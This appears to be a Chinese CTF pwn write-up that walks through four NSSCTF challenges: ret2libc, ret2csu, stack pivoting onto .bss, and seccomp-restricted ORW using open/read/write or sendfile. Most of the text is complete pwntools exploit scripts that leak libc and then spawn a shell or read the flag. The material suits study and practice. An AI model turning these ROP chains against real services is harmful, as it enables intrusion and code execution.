打开来直接就能看见栈溢出，gets函数+不检测长度

接下来直接打就好了，直接打ret2libc

![](./images/172.webp)

```python
pop_rdi = 0x400c83
ret = 0x4006b9
```

这一题还需要注意一下栈对齐

```python
from pwn import *
from LibcSearcher import *
context(arch = 'amd64', os = 'linux', log_level = 'debug')
io = remote('node5.anna.nssctf.cn', 28661)

elf = ELF('./pwn')
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
encrypt = 0x4009A0
pop_rdi = 0x400c83
ret = 0x4006b9
offset = 0x50+8

payload = b'a'*offset
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(encrypt)
io.sendlineafter(b'Input your choice!',str(1))
io.sendlineafter(b'be encrypted',payload)

puts_addr = u64(io.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
libc = LibcSearcher('puts', puts_addr)
libc_base = puts_addr - libc.dump('puts')
system_addr = libc_base + libc.dump('system')
bin_sh = libc_base + libc.dump('str_bin_sh')

payload2 = b'a'*offset
payload2 += p64(ret)
payload2 += p64(pop_rdi)
payload2 += p64(bin_sh)
payload2 += p64(system_addr)
io.sendline(payload2)
io.interactive()
```

![](./images/173.webp)

## ret2csu

![](./images/174.webp)

保护：

![](./images/175.webp)

来看看IDA

![](./images/176.webp)

![](./images/177.webp)

很明显的栈溢出

这题提示给的很明确了就是ret2csu，这边我也是跟着博客重温了一下，之前去年暑假学的有点遗忘了

<https://tamoly.github.io/2025/07/06/%E6%A0%88%E7%9F%A5%E8%AF%86%E7%82%B9/ret2csu/index.html>

什么是ret2csu，因为我们很多时候找不到函数前六个参数的寄存器对应的gadgets，所以这个主要是在利用x64的__libc_csu_init函数中的gadgets

这个__libc_csu_init函数是用来对libc初始化的，所以一般这个函数一直都在那边

![](./images/178.webp)

可以看到的确初始化libc的基本上都会有这个函数

```python
.text:0000000000401250 ; =============== S U B R O U T I N E =======================================
.text:0000000000401250
.text:0000000000401250 ; void __fastcall _libc_csu_init(unsigned int, __int64, __int64)
.text:0000000000401250                 public __libc_csu_init
.text:0000000000401250 __libc_csu_init proc near               ; DATA XREF: _start+1A↑o
.text:0000000000401250 ; __unwind {
.text:0000000000401250                 endbr64
.text:0000000000401254                 push    r15
.text:0000000000401256                 lea     r15, __frame_dummy_init_array_entry
.text:000000000040125D                 push    r14
.text:000000000040125F                 mov     r14, rdx
.text:0000000000401262                 push    r13
.text:0000000000401264                 mov     r13, rsi
.text:0000000000401267                 push    r12
.text:0000000000401269                 mov     r12d, edi
.text:000000000040126C                 push    rbp
.text:000000000040126D                 lea     rbp, __do_global_dtors_aux_fini_array_entry
.text:0000000000401274                 push    rbx
.text:0000000000401275                 sub     rbp, r15
.text:0000000000401278                 sub     rsp, 8
.text:000000000040127C                 call    _init_proc
.text:0000000000401281                 sar     rbp, 3
.text:0000000000401285                 jz      short loc_4012A6
.text:0000000000401287                 xor     ebx, ebx
.text:0000000000401289                 nop     dword ptr [rax+00000000h]
.text:0000000000401290
.text:0000000000401290 loc_401290:                             ; CODE XREF: __libc_csu_init+54↓j
.text:0000000000401290                 mov     rdx, r14
.text:0000000000401293                 mov     rsi, r13
.text:0000000000401296                 mov     edi, r12d
.text:0000000000401299                 call    ds:(__frame_dummy_init_array_entry - 403E10h)[r15+rbx*8]
.text:000000000040129D                 add     rbx, 1
.text:00000000004012A1                 cmp     rbp, rbx
.text:00000000004012A4                 jnz     short loc_401290
.text:00000000004012A6
.text:00000000004012A6 loc_4012A6:                             ; CODE XREF: __libc_csu_init+35↑j
.text:00000000004012A6                 add     rsp, 8
.text:00000000004012AA                 pop     rbx
.text:00000000004012AB                 pop     rbp
.text:00000000004012AC                 pop     r12
.text:00000000004012AE                 pop     r13
.text:00000000004012B0                 pop     r14
.text:00000000004012B2                 pop     r15
.text:00000000004012B4                 retn
.text:00000000004012B4 ; } // starts at 401250
.text:00000000004012B4 __libc_csu_init endp
```

主要利用的是下边两部分的汇编，我们先来看第一段

```python
.text:00000000004012A6 loc_4012A6:                             ; CODE XREF: __libc_csu_init+35↑j
.text:00000000004012A6                 add     rsp, 8
.text:00000000004012AA                 pop     rbx
.text:00000000004012AB                 pop     rbp
.text:00000000004012AC                 pop     r12
.text:00000000004012AE                 pop     r13
.text:00000000004012B0                 pop     r14
.text:00000000004012B2                 pop     r15
.text:00000000004012B4                 retn
.text:00000000004012B4 ; } // starts at 401250
```

这边首先是add抬高了一位，当然我们直接栈溢出转过来的时候可以直接从下边的pop rbx开始

后边的内容可以看到基本上都是pop，一个个pop寄存器参数，弹给rbx，rbp，r12，r13，r14，r15

这边我们一般把rbx设置为0，方便后边call ds:(__frame_dummy_init_array_entry - 403E10h)[r15+rbx*8]

就可以直接r15设置啥就是啥了，不用考虑rbx了

而同时我们也一般把rbp设置为1，因为这个后边就是add rbx,1和cmp，是1的话就和加1之后的rbp一样了，就不用跳转了

最后通过ret我们跳到下边这个第二段

接着看第二段

```python
.text:0000000000401290 loc_401290:                             ; CODE XREF: __libc_csu_init+54↓j
.text:0000000000401290                 mov     rdx, r14
.text:0000000000401293                 mov     rsi, r13
.text:0000000000401296                 mov     edi, r12d
.text:0000000000401299                 call    ds:(__frame_dummy_init_array_entry - 403E10h)[r15+rbx*8]
.text:000000000040129D                 add     rbx, 1
.text:00000000004012A1                 cmp     rbp, rbx
.text:00000000004012A4                 jnz     short loc_401290
.text:00000000004012A6
```

可以看到这边的顺序不是固定的，需要具体情况具体分析

这边是先把r14给了rdx，r13给了rsi，r12给了edi

这个时候rdi值是0，我们是可以控制rdi的值的

只需要把东西在第一段压入r12，之后执行mov edi, r12d的时候rdi就会被设置为r12的低32位了

call直接跳转到r15的位置，因为我们把rbp搞成0了

后边的jzn也已经被我们绕过了

最后这个第二段走完之后我们又会走到第一段，不过六个寄存器都没用了，随便设置就好了，我们只要控制好rdi,rsi,rdx三个寄存器即可，直接填充7*8个字符到返回地址之后设置返回地址即可

rdi,rsi,rdx就可以拿来填充write函数了

这边放一份脚本，也是tamoly师傅博客上的

```python
def ret_csu(r12, r13, r14, r15, last):
	payload = b'a'* offset                #填充偏移量
	payload += p64(csu1) + p64(0)
	#p64(csu1) 到pop rbx,rbp,r12,r13,r14,r15
	#p64(0) rsp+8的填充
	payload += p64(0) + p64(1)
	#rbx=0 call指令跳转到对应的地方(这里是跳转到r15)
	#rbp=1 不重新执行2段
	payload += p64(r12) + p64(r13) + p64(r14) + p64(r15)
	#三个参数的寄存器(这里是rdi=edi=r12 rsi=r13 rdx=r14 r15是我们想调用的函数)
	payload += p64(csu2)
	payload+=b'a'*56+p64(last)            #填充 最后返回地址
	io.sendline(payload)
```

之后我们就开始针对这一题看吧，其实分析的蛮全面了，我们一开始构造栈溢出

```python
payload = b'a'*offset
```

之后溢出后直接跳到第一段，然后一个个寄存器设置值，最后构造的是write(1,write_got,8)

```python
payload += p64(csu1_addr)   #我跳过了那个add，所以这边不用p64（0），不然是需要的
payload += p64(0)+p64(1)
payload += p64(1)+p64(write_got)+p64(8)+p64(write_got)
```

设置完之后再到第二段即可跳转回去

```python
payload += p64(csu2_addr)+b'a'*(7*8)+p64(main_addr)
```

![](./images/179.webp)

来写exp吧，这题给了libc，不用search了

```python
from pwn import *

context(arch='amd64', os='linux', log_level='debug')

io = remote('node5.anna.nssctf.cn', 21340)
elf = ELF('./ret2csu')
libc = ELF('./libc.so.6')

write_got = elf.got['write']
write_plt = elf.plt['write']
main_addr = elf.sym['main']

pop_rdi = 0x4012b3
ret = 0x40101a
csu1_addr = 0x4012aa
csu2_addr = 0x401290
offset = 0x100 + 8

payload = b'a' * offset
payload += p64(csu1_addr)   #我跳过了那个add，所以这边不用p64（0），不然是需要的
payload += p64(0)+p64(1)
payload += p64(1)+p64(write_got)+p64(8)+p64(write_got)
payload += p64(csu2_addr)+b'a'*(7*8)+p64(main_addr)

io.recvuntil(b"Input:\n")
io.send(payload)

io.recvuntil(b"Ok.\n")
write_addr = u64(io.recvn(8))

log.success("write_addr = " + hex(write_addr))

libc_base = write_addr - libc.sym['write']
system_addr = libc_base + libc.sym['system']
bin_sh = libc_base + next(libc.search(b'/bin/sh'))

payload2 = b'a' * offset
payload2 += p64(pop_rdi)
payload2 += p64(bin_sh)
payload2 += p64(ret)           # 栈对齐
payload2 += p64(system_addr)

io.recvuntil(b"Input:\n")
io.send(payload2)
io.interactive()
```

![](./images/180.webp)

## rbp

![](./images/181.webp)

保护：

![](./images/182.webp)

打开IDA分析

![](./images/183.webp)

![](./images/184.webp)

打开看到一个明显的栈溢出，但溢出空间不是很大，很小一个

需要我们栈迁移

![](./images/185.webp)

main函数里边的初始化部分还存在一个sandbox函数

禁止execve，是一道ORW题目

栈溢出+栈迁移+ORW

![](./images/186.png)

利用最后的leave retn，我们可以实现栈迁移

注意这边实际上是在

```python
mov rsp, rbp
pop rbp
```

所以我们返回的时候要从这个0x40127F开始，不然上边push rbp又给冲掉了

![](./images/187.png)

这样子就能把第二次的输入直接读到我们想要的位置了

好开始伪造rbp进行栈迁移，直接到.bss段

![](./images/188.webp)

我们可以直接选落在 `.bss/.data` 所在那个 RW LOAD 段的已映射可写页里的一块空地方，比如是0x404800

所以我们第一次是先移到.bss段，再返回上边的位置再次获得以此输入机会

```python
bss = 0x404800
payload1 = b'A' * 0x210 + p64(bss) + p64(0x40127F)
```

于是当前vuln执行完之后执行leave;ret，然后rbp=bss，rip=0x40127F

所以我们第二次read的时候读入位置会变成

```python
[rbp - 0x210] = [0x404800 - 0x210] = 0x4045f0
```

这样子我们第二次输入就能直接读到.bss里边，因为第二次read的起点已经变成了bss-0x210，所以我们覆盖saved rbp=bss-0x210，saved rip=leave_ret

```python
payload2 = p64(next_rbp) + p64(pop_rdi) + p64(puts_got) + p64(puts_plt) + p64(vuln)
payload2 = Payload.ljust(0x210, b'\x00') + p64(bss - 0x210) + p64(leave_ret)
```

所以两次leave，ret之后rsp就会正式落到我们的fake stack上边去了，有了足够大的栈空间

之后就是要泄露libc_base地址了，我们直接利用puts函数传参，在第二次payload直接输出puts的真实地址即可

有了libc_base我们就可以直接拿来ORW了，大概就这样

```python
open("./flag", 0)
read(3, flag_buf, 0x50)
write(1, flag_buf, 0x50)
```

传三参，我们需要rdi，rsi，rdx

![](./images/189.webp)

有rdi，有rsi，但是没有rdx，所以我们还是需要去libc里边搞一个pop rdx;ret才行

还有就是这里记得要写”./flag\x00\x00”，保持八字节对齐

```python
from pwn import *
context.log_level = 'debug'
io = remote('node4.anna.nssctf.cn', 21685)

elf = ELF('./rbp')
libc = ELF('./libc.so.6')

# ---------------- 基本地址 ----------------
vuln        = 0x40127f          # 跳过函数序言，重新进入 read
leave_ret   = 0x4012bf          # 真正做 pivot 的 gadget
pop_rdi     = 0x401353
pop_rsi_r15 = 0x401351
ret         = 0x40101a          # 对齐用

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']

# ---------------- fake stack 规划 ----------------
# 注意：0x404800 不是“.bss 起点”，而是 RW 段同页里手动挑的一块干净区域
fake_rbp = 0x404800             # 第一次把 rbp 改到这里
stage2   = fake_rbp - 0x210     # 第二次输入实际落点
next_rbp = 0x404b00             # leak 完后，为第三次 read 准备的新 rbp
stage3   = next_rbp - 0x210     # 第三次输入实际落点
flag_buf = 0x404d80             # 读 flag 内容到这里

# ---------------- stage 1 ----------------
# 作用：不是真正执行 ROP，而是把下一次 read 的目标位置改到 .bss / RW 段
payload1 = b'A' * 0x210
payload1 += p64(fake_rbp)       # 覆盖 saved rbp
payload1 += p64(vuln)           # 覆盖 saved rip，回到 vuln+0xf
io.sendafter(b'try it\n', payload1)

# ---------------- stage 2 ----------------
# 作用：在 stage2 上铺 fake stack，真正 pivot 过去，然后 leak puts
#
# pivot 后的执行流：
#   rbp = next_rbp
#   rip = pop_rdi
#   pop rdi -> puts_got
#   call puts@plt
#   return to vuln
#
payload2 = flat(
    next_rbp,                   # 最后一次 leave 时会被弹进 rbp
    pop_rdi,
    puts_got,
    puts_plt,
    vuln
)

# 把 fake stack 区填满到 saved rbp / saved rip 的位置
payload2 = payload2.ljust(0x210, b'\x00')
payload2 += p64(stage2)         # 覆盖本轮 saved rbp
payload2 += p64(leave_ret)      # 覆盖本轮 saved rip，触发真正 pivot
io.sendafter(b'try it\n', payload2)

# 第二轮 puts(buf) 因为 payload2 开头是 next_rbp，最低字节通常是 \x00，所以只会打印一个空行
io.recvline()

# 接收 puts(puts_got) 打出来的真实地址
leak = u64(io.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
libc.address = leak - libc.sym['puts']
log.success(f'libc base = {hex(libc.address)}')

# 同步到下一次 "try it"
io.recvuntil(b'try it\n')

# libc 里需要的地址
pop_rdx  = libc.address + 0x142c92   # pop rdx ; ret
open_    = libc.sym['open']
read_    = libc.sym['read']
write_   = libc.sym['write']

# ---------------- stage 3 ----------------
# open("./flag", 0)
# read(3, flag_buf, 0x50)
# write(1, flag_buf, 0x50)
#

# 最后一次 leave 会把这 8 字节弹进 rbp，但后面不会再用 rbp，所以没关系。
payload3 = flat(
    b'./flag\x00\x00',

    # open("./flag", 0)
    pop_rdi, stage3,
    pop_rsi_r15, 0, 0,
    ret, open_,

    # read(3, flag_buf, 0x50)
    pop_rdi, 3,
    pop_rsi_r15, flag_buf, 0,
    pop_rdx, 0x50,
    ret, read_,

    # write(1, flag_buf, 0x50)
    pop_rdi, 1,
    pop_rsi_r15, flag_buf, 0,
    pop_rdx, 0x50,
    ret, write_
)

payload3 = payload3.ljust(0x210, b'\x00')
payload3 += p64(stage3)
payload3 += p64(leave_ret)
io.send(payload3)

io.interactive()
```

拿ai完善了一下，清晰多了

![](./images/190.webp)

## 不可名状的东西

![](./images/191.webp)

保护：

![](./images/192.webp)

打开IDA看看

![](./images/193.webp)

可以看到这又是一个很明显的栈溢出以及栈迁移，因为给的栈空间很小，所以一开始是想构造一个栈迁移之后泄露libc_base然后直接system提权的，但是发现报错了

![](./images/194.webp)

看了程序没看到有过滤，但是写了一个脚本回显了 SIGSYS ，看来execve被过滤了，只能利用ORW来做这道题

那跟上一题其实差不多，都是先利用栈溢出来进行栈迁移，最后利用ORW读出flag

唯一不太一样的是这一题的大小不够，ORW想全部执行空间不够，所以我们可以改用sendfile()函数来替代read()和write()函数

```python
from pwn import *
context(arch="amd64",os="linux",log_level="debug")
io = remote("node6.anna.nssctf.cn", 22633)
elf  = ELF("./level1")
libc = ELF("./libc.so.6")

puts_got  = elf.got["puts"]
puts_plt  = elf.plt["puts"]
read_again = 0x4011ef
leave_ret  = 0x40120f
pop_rdi    = 0x4011c5
bss        = 0x404200
stage2     = bss
next_rbp   = bss + 0xa8
stage3     = bss + 0x28

io.recvuntil(b"name!")

payload1  = b"\x00" * 0x80
payload1 += p64(bss + 0x80)
payload1 += p64(read_again)
io.send(payload1)

payload2  = p64(next_rbp)
payload2 += p64(pop_rdi)
payload2 += p64(puts_got)
payload2 += p64(puts_plt)
payload2 += p64(read_again)
payload2  = payload2.ljust(0x80, b"\x00")
payload2 += p64(stage2)
payload2 += p64(leave_ret)
io.send(payload2)

io.recvline(timeout=2)
puts_addr = u64(io.recvn(6).ljust(8, b"\x00"))
libc_base = puts_addr - libc.sym["puts"]

pop_rsi     = libc_base + 0x2be51
pop_rdx_rbx = libc_base + 0x904a9
pop_rcx     = libc_base + 0x3d1ee

open_addr = libc_base + libc.sym["open"]
sendfile  = libc_base + libc.sym["sendfile"]

# 其实就是在上一题基础上改成了open("./flag",0) + sendfile(1,3,0,0x40)
payload3  = b"./flag\x00\x00"

payload3 += p64(pop_rdi) + p64(stage3)
payload3 += p64(pop_rsi) + p64(0)
payload3 += p64(open_addr)

payload3 += p64(pop_rdi) + p64(1)
payload3 += p64(pop_rsi) + p64(3)
payload3 += p64(pop_rdx_rbx) + p64(0) + p64(0)
payload3 += p64(pop_rcx) + p64(0x40)
payload3 += p64(sendfile)

payload3 += p64(stage3) + p64(leave_ret)
io.send(payload3)

io.interactive()
```

![](./images/195.webp)

也是终于复盘完了，完成了当年没完成的，只是最后的栈迁移和ORW还是不太熟练，还得再练练
